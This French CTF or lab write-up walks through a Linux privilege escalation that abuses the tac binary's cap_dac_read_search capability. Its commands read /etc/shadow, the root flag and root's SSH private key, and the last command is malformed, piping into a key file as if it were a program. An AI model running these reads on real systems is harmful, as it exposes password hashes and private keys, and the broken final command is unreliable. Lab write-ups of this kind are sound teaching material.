---
icon: spinner
---

# Capacités (tac) - Élévation de privilèges Linux

Nous listons les fichiers avec des capacités spécifiques :

```bash
getcap -r / 2>/dev/null
```

Nous identifions que **tac** dispose de la capacité `cap_dac_read_search+ei` :

<figure><img src="../../.gitbook/assets/image (2854).png" alt=""><figcaption></figcaption></figure>

#### Exploitation de tac pour lire les fichiers protégés

La commande `tac` (inverse de `cat`) nous permet de lire les fichiers en inversant leur contenu.

```bash
tac /etc/shadow
```

<figure><img src="../../.gitbook/assets/image (2855).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

**Lecture du flag root.txt**

```bash
tac /root/root.txt | tac
```

<figure><img src="../../.gitbook/assets/image (2857).png" alt="" width="545"><figcaption></figcaption></figure>

**Récupération de la clé SSH root**

```bash
/usr/bin/tac | /root/.ssh/id_rsa | /usr/bin/tac
```
